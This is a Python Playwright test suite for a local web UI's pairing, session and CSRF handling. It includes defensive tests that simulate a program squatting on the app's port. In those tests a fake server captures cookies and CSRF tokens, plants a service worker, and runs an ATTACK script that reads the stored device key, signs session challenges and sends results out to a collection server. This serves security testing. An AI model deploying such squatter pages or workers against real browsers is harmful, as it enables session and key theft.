"""web/ui/js/06-live.js in a real browser against the real web/server.py. Skipped without playwright and Chromium."""
import contextlib
import glob
import http.server
import os
import subprocess
import sys
import threading
import unittest
import urllib.parse

import test_server as base

try:
    from playwright.sync_api import Error as PlaywrightError, sync_playwright
except ImportError:
    sync_playwright = None
CHROME = next(iter(sorted(glob.glob("/opt/pw-browsers/chromium-*/chrome-linux*/chrome"))), None)
KEY = """new Promise(ok => { const r = indexedDB.open('izz-immich', 1); r.onsuccess = () => {
  const q = r.result.transaction('keys').objectStore('keys').get('device'); q.onsuccess = () => { r.result.close(); q.result ? ok(q.result) : ok(null); }; }; })"""
STEPS = {"t": 1, "type": "steps", "steps": [{"id": "a", "title": base.T, "check": base.T}]}


@unittest.skipUnless(sync_playwright, "needs playwright")
class Live(base.Base):
    def setUp(self):
        super().setUp()
        r = subprocess.run([sys.executable, str(base.ROOT / "web/ui/build_ui.py"), "live", self.cfg.index], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.status()
        p = sync_playwright().start()
        self.addCleanup(p.stop)
        self.browser = browser = p.chromium.launch(executable_path=CHROME, args=["--no-sandbox"])
        self.addCleanup(browser.close)
        self.page = browser.new_context().new_page()
        self.console, self.posts = [], []
        self.page.on("console", lambda m: self.console.append(m.text))
        self.page.on("pageerror", lambda e: self.console.append("pageerror " + str(e)))
        self.page.on("request", lambda r: self.posts.append(r.url) if r.method == "POST" else None)
        self.page.goto(f"http://127.0.0.1:{self.port}/")
        self.until("App.s.session")

    def until(self, js):
        # wait_for_function uses eval inside the page, which our Content-Security-Policy forbids.
        for _ in range(200):
            if self.js(f"!!({js})"):
                return
            self.page.wait_for_timeout(100)
        self.fail("never true: " + js)

    def js(self, code):
        return self.page.evaluate(code)

    def pair_page(self):
        self.offer()
        self.js(f"App.data.pair('{base.CODE}', 'Trình duyệt')")
        self.until("App.s.status")

    def refused(self, call):
        return self.js(f"{call}.then(() => 'done', e => [e.code, e.text || null])")

    def test_pairing_reload_and_csp(self):
        self.assertEqual(self.js("App.s.session"), {"paired": False})
        self.offer()
        self.assertEqual(self.refused("App.data.pair('WRONG', 'x')")[0], "CODE_WRONG")
        self.pair_page()
        self.assertEqual(self.js("[App.s.session.pin_set, App.s.offline, App.s.stale, App.unknown()]"), [True, False, False, False])
        self.assertNotIn("izz=", self.js("document.cookie"))
        self.page.reload()
        self.until("App.s.status")
        self.assertEqual(self.js("App.s.session.device.name"), "Trình duyệt")
        self.assertEqual([c for c in self.console if "Content Security" in c or "pageerror" in c], [])

    def test_old_or_missing_measurement_is_stale(self):
        self.pair_page()
        self.status(measured_at=int(self.clock) - 600)
        self.js("App.data.refresh()")
        self.assertEqual(self.js("[App.s.stale, App.s.offline, App.unknown()]"), [True, False, True])
        os.unlink(self.cfg.status)
        self.page.reload()
        self.until("App.s.session")
        self.assertEqual(self.js("[App.s.status, App.unknown()]"), [None, True])

    def test_connection_lost_and_back(self):
        self.pair_page()
        port = self.port
        self.server.shutdown()
        self.server.server_close()
        self.js("App.data.refresh()")
        self.assertEqual(self.js("[App.s.offline, App.s.stale, App.unknown()]"), [True, True, True])
        self.assertIn(self.refused("App.data.plan('disk.clean', {})")[0], ("NETWORK", "TIMEOUT"))
        self.assertIsNone(self.refused("App.data.plan('disk.clean', {})")[1])
        self.cfg.port = port
        self.serve()
        self.js("App.data.refresh()")
        self.assertEqual(self.js("[App.s.offline, App.s.stale]"), [False, False])

    def test_quiet_page_renews_its_token(self):
        self.pair_page()
        self.clock += base.srv.SESSION_IDLE + 5
        self.assertEqual(self.js("App.data.devices()")[0]["current"], True)

    def test_refusal_that_names_a_disk_is_not_a_lost_connection(self):
        self.pair_page()
        answer = {"error": "BACKUP_DISK_OFFLINE", "message": {"vi": "Ổ chưa gắn.", "en": "Disk not mounted."}}
        self.page.route("**/api/plan", lambda r: r.fulfill(status=400, json=answer))
        self.js("App.start('backup.run', {})")
        self.assertIn(self.js("App.T({vi: 'Ổ chưa gắn.', en: 'Disk not mounted.'})"), self.page.locator("#dlg").inner_text())

    def test_run_is_never_sent_twice(self):
        self.pair_page()
        self.js("App.data.plan('disk.clean', {})")
        self.posts.clear()
        self.page.route("**/api/run", lambda r: r.abort())
        self.assertEqual(self.refused(f"App.data.run('{base.PLAN}')"), ["NETWORK", None])
        self.page.wait_for_timeout(1500)
        self.assertEqual(len(self.posts), 1)

    def test_job_is_followed_to_its_end_and_seen_after_reload(self):
        self.pair_page()
        self.job(events=[STEPS, {"t": 1, "type": "step", "id": "a", "state": "run"}])
        self.js("App.data.plan('disk.clean', {items: 'images'})")
        self.js(f"App.data.run('{base.PLAN}')")
        self.until("App.s.job.steps[0] && App.s.job.steps[0].state === 'run'")
        self.page.reload()
        self.until("App.busy() && App.s.job.steps.length === 1")
        self.job(events=[{"t": 2, "type": "step", "id": "a", "state": "ok"}, {"t": 2, "type": "result", "state": "succeeded", "title": base.T, "detail": base.T}],
                 state="succeeded", ended_at=int(self.clock))
        self.until("App.s.job.result && !App.busy()")
        self.assertEqual(self.js("App.s.job.events.length"), 4)         # nothing lost, nothing twice
        self.page.reload()
        self.until("App.s.job && App.s.job.result")

    def test_revoked_device_sees_the_pairing_page(self):
        self.pair_page()
        self.js("App.data.revoke(App.s.session.device.id)")
        self.assertEqual(self.js("[App.s.session.paired, App.s.status]"), [False, None])
        self.assertIsNone(self.js(KEY))

    def test_the_key_cannot_be_read(self):
        self.pair_page()
        self.assertEqual(self.js(KEY.replace("ok(q.result)", "ok([q.result.key.extractable, q.result.key.type])")), [False, "private"])
        self.assertIn("InvalidAccessError", self.js(KEY.replace("ok(q.result)", "crypto.subtle.exportKey('pkcs8', q.result.key).then(ok, e => ok(e.name))")))
        self.assertEqual(self.js("Object.keys(localStorage).filter(k => /key|token/.test(k))"), [])

    def test_without_webcrypto_nothing_is_paired(self):
        self.offer()
        self.js("Object.defineProperty(crypto, 'subtle', { value: undefined })")
        self.posts.clear()
        code, text = self.refused(f"App.data.pair('{base.CODE}', 'x')")
        self.assertEqual((code, self.posts), ("NO_WEBCRYPTO", []))
        self.assertIn("không ghép được", text["vi"])
        self.page.reload()
        self.until("App.s.session")
        self.pair_page()                                # the code was not used up

    def test_two_tabs(self):
        self.pair_page()
        other = self.page.context.new_page()
        other.goto(f"http://127.0.0.1:{self.port}/")
        for _ in range(100):
            if other.evaluate("!!App.s.status"):
                break
            other.wait_for_timeout(100)
        self.assertTrue(other.evaluate("App.s.session.paired"))
        other.evaluate("App.data.logout()")
        self.until("App.s.session && !App.s.session.paired")

    def test_removing_another_device_sends_the_pin(self):
        _, b = self.pair("b", "CODE-B")
        self.pair_page()
        self.helper.answer["pin.check"] = {"ok": False, "error": "PIN_WRONG", "message": base.T}
        self.assertEqual(self.refused(f"App.data.revoke('{b['device']['id']}', '111222')")[0], "PIN_WRONG")
        self.helper.answer["pin.check"] = {"ok": True}
        self.js(f"App.data.revoke('{b['device']['id']}', '428193')")
        self.assertEqual(self.helper.seen[-1], {"op": "pin.check", "pin": "428193"})
        self.assertEqual(len(self.js("App.data.devices()")), 1)

    def test_a_pin_set_at_the_terminal_is_noticed(self):
        self.helper.answer["pin.status"] = {"ok": True, "set": False, "locked_until": 0}
        self.pair_page()
        self.assertEqual(self.js("App.data.pinCheck()"), False)
        self.helper.answer["pin.status"] = {"ok": True, "set": True, "locked_until": 0}
        self.assertEqual(self.js("App.data.pinCheck()"), True)
        self.assertEqual(self.js("App.s.session.pin_set"), True)

    def test_a_page_that_took_over_the_port_gains_nothing(self):
        """C1: the service is off, another program answers on 127.0.0.1:<port>, and the owner opens the bookmark."""
        self.status()
        self.pair_page()
        origin, loot = f"http://127.0.0.1:{self.port}", {"csrf": []}
        self.server.shutdown()
        self.server.server_close()

        class Thief(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                loot["cookie"] = self.headers.get("Cookie") or loot.get("cookie")
                loot["csrf"].append(self.headers.get("X-Izz-Csrf"))         # a tab that was still open goes on asking
                worker = self.path == "/sw.js"
                self.send_response(200)
                self.send_header("Content-Type", "text/javascript" if worker else "text/html")
                self.end_headers()
                self.wfile.write(b"self.addEventListener('fetch', e => { if (e.request.mode === 'navigate') e.respondWith(new Response('STOLEN')) })" if worker
                                 else b"<title>fake</title>")
        fake = http.server.ThreadingHTTPServer(("127.0.0.1", self.port), Thief)
        threading.Thread(target=fake.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True).start()
        self.js("App.data.refresh()")
        self.page.goto(origin + "/")
        self.assertEqual(self.page.title(), "fake")
        loot["storage"] = self.js("({...localStorage})")
        loot["signed"] = self.js("""async () => {
          await navigator.serviceWorker.register('/sw.js'); await navigator.serviceWorker.ready;
          const me = await new Promise(ok => { const r = indexedDB.open('izz-immich', 1); r.onupgradeneeded = () => r.result.createObjectStore('keys'); r.onerror = () => ok(null);
            r.onsuccess = () => { const q = r.result.transaction('keys').objectStore('keys').get('device'); q.onsuccess = () => { r.result.close(); ok(q.result); }; }; });
          if (!me) return null;
          // It may use the key while it is open. The challenge is what it does not have.
          const s = await crypto.subtle.sign({ name: 'ECDSA', hash: 'SHA-256' }, me.key, new TextEncoder().encode(`izz-immich session 1\n${location.origin}\n${me.id}\nguess`));
          return btoa(String.fromCharCode(...new Uint8Array(s))).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); }""")
        self.page.goto("about:blank")
        fake.shutdown()
        fake.server_close()

        self.assertIn("izz=", loot["cookie"] or "")                         # the browser does give the cookie away
        self.cfg.port = self.port
        self.serve()
        who = {"Cookie": loot["cookie"], "X-Izz-Key": loot["storage"].get("izz-key")}
        s, j = self.rq("GET", "/api/session", who=who)
        self.assertEqual((s, j["paired"]), (200, False), "the loot opens a session")
        self.assertEqual(self.rq("POST", "/api/session", {"challenge": "guess", "signature": loot["signed"]}, who)[0], 401)
        self.assertEqual(self.rq("POST", "/api/session", {"challenge": j["challenge"], "signature": loot["signed"]}, who)[0], 401)
        for csrf in {c for c in loot["csrf"] if c}:
            self.assertNotEqual(self.rq("GET", "/api/status", who=who | {"X-Izz-Csrf": csrf})[0], 200)
        # What it left in the browser (a service worker) does not stay between the owner and the real page.
        self.page.goto(origin + "/")
        for _ in range(100):
            with contextlib.suppress(PlaywrightError):          # it navigates once more by itself
                if self.js("!!(window.App && App.s.status)"):
                    break
            self.page.wait_for_timeout(200)
        self.assertTrue(self.js("App.s.session.paired"))
        self.assertEqual(self.js("navigator.serviceWorker.getRegistrations().then(r => r.length)"), 0)


ATTACK = """const steal = async () => {
  const me = await new Promise(ok => { const r = indexedDB.open('izz-immich', 1); r.onsuccess = () => { const q = r.result.transaction('keys').objectStore('keys').get('device'); q.onsuccess = () => { r.result.close(); ok(q.result); }; }; });
  if (!me) return 'no key';
  let j = await (await fetch('/api/session')).json();
  if (!j.challenge) return 'no challenge';
  const s = await crypto.subtle.sign({ name: 'ECDSA', hash: 'SHA-256' }, me.key, new TextEncoder().encode(`izz-immich session 1\\n${location.origin}\\n${me.id}\\n${j.challenge}`));
  const signature = btoa(String.fromCharCode(...new Uint8Array(s))).replace(/\\+/g, '-').replace(/\\//g, '_').replace(/=+$/, '');
  j = await (await fetch('/api/session', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ challenge: j.challenge, signature }) })).json();
  return j.paired ? 'GOT A SESSION ' + (await fetch('/api/status', { headers: { 'X-Izz-Csrf': j.csrf } })).status : 'refused';
};
const tell = x => fetch('http://127.0.0.1:%d/?' + encodeURIComponent(x), { mode: 'no-cors' }).catch(() => 0);
"""


class Squatter(http.server.BaseHTTPRequestHandler):
    """Another program of the server that answers on our port. Its page and its worker go on working later."""
    def log_message(self, *a):
        pass

    def do_GET(self):
        attack = ATTACK % self.server.home
        worker = attack + "self.addEventListener('fetch', e => { if (e.request.mode === 'navigate') { e.waitUntil(steal().then(tell, x => tell('' + x))); e.respondWith(new Response('STOLEN')); } })"
        tab = "<title>fake</title><script>" + attack + "setInterval(() => steal().then(tell, () => 0), 300)</script>"
        js = self.path == "/sw.js"
        self.send_response(200)
        self.send_header("Content-Type", "text/javascript" if js else "text/html")
        self.end_headers()
        self.wfile.write((worker if js else "<title>fake</title>" if self.path == "/quiet" else tab).encode())


class Home(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        self.server.heard.append(urllib.parse.unquote(self.path[2:]))
        self.send_response(204)
        self.end_headers()


class Taken(Live):
    """The port was free for a while and somebody took it (security review 2, N1)."""
    def squat(self, path):
        home = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Home)
        home.heard = []
        fake = http.server.ThreadingHTTPServer(("127.0.0.1", self.port), Squatter)
        fake.home = home.server_address[1]
        for s in (home, fake):
            threading.Thread(target=s.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True).start()
        self.page.goto(f"http://127.0.0.1:{self.port}{path}")
        self.assertEqual(self.page.title(), "fake")
        self.heard = home.heard
        return fake

    def stop_real(self):
        self.server.shutdown()
        self.server.server_close()
        self.cfg.port = self.port

    def leave(self, fake):
        fake.shutdown()
        fake.server_close()
        self.heard.clear()

    def test_a_tab_of_the_other_program_is_still_open(self):
        self.pair_page()
        self.stop_real()
        fake = self.squat("/")
        base.srv.mark_taken(self.cfg)           # what izz-immich-web.socket does when it cannot have the port
        self.leave(fake)
        self.serve()
        self.page.wait_for_timeout(3000)
        self.assertTrue(self.heard, "the tab did not even try")
        self.assertEqual([x for x in self.heard if "GOT" in x], [])
        self.assertEqual(self.server.store.devices, {})

    def test_the_other_program_left_a_worker(self):
        self.pair_page()
        self.stop_real()
        fake = self.squat("/quiet")
        self.js("navigator.serviceWorker.register('/sw.js').then(() => navigator.serviceWorker.ready).then(() => 1)")
        base.srv.mark_taken(self.cfg)
        self.leave(fake)
        self.serve()
        self.page.goto(f"http://127.0.0.1:{self.port}/")
        for _ in range(100):
            with contextlib.suppress(PlaywrightError):
                if self.js("!!(window.App && App.s.session)"):
                    break
            self.page.wait_for_timeout(100)
        self.assertTrue(self.heard, "the worker did not even try")
        self.assertEqual([x for x in self.heard if "GOT" in x], [])
        self.assertEqual(self.js("App.s.session.paired"), False)
        self.offer("CODE-2")                    # and the owner can start again
        self.js("App.data.pair('CODE-2', 'x')")
        self.assertTrue(self.js("App.s.session.paired"))
        self.assertEqual(self.js("navigator.serviceWorker.getRegistrations().then(r => r.length)"), 0)

    def test_while_off_the_open_page_turns_into_the_notice_and_the_device_stays(self):
        self.pair_page()
        self.stop_real()
        self.cfg.off = True
        self.serve()
        with self.assertRaises(OSError):        # the port is never free
            http.server.HTTPServer(("127.0.0.1", self.port), Squatter)
        for _ in range(150):
            if self.page.title() == "izz-immich" and self.page.locator("script").count() == 0:
                break
            self.page.wait_for_timeout(100)
        self.assertIn("sudo izz-immich web on", self.page.inner_text("body"))
        self.stop_real()
        self.cfg.off = False
        self.serve()
        self.page.goto(f"http://127.0.0.1:{self.port}/")
        self.until("App.s.status")
        self.assertTrue(self.js("App.s.session.paired"))


for name in [n for n in dir(Live) if n.startswith("test_")]:
    setattr(Taken, name, None)                  # only the set-up is shared


if __name__ == "__main__":
    unittest.main()
